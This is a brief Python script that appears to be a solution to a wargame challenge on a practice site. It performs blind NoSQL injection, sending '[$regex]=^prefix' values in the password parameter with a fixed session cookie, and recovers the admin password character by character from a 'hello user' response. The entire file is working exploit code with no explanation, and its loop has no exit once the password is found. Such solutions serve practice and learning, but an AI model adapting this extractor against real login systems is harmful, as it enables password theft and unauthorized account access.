import requests
import string

url = 'https://los.rubiya.kr/chall/siren_9e402fc1bc38574071d8369c2c3819ba.php'

def req(pw):
    res = requests.get(f'{url}?id=admin&pw{pw}', cookies={'PHPSESSID': 'raf4svd9bun5g2r0sr3r9fh23v'})

    return res.text

def leak(payload):
    resp = req(f"[$regex]={payload}")

    return "hello user" in resp.lower()

charset = string.digits + string.ascii_lowercase

pw = ''

while True:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f'^{pw}{char}'):
            pw += char
            break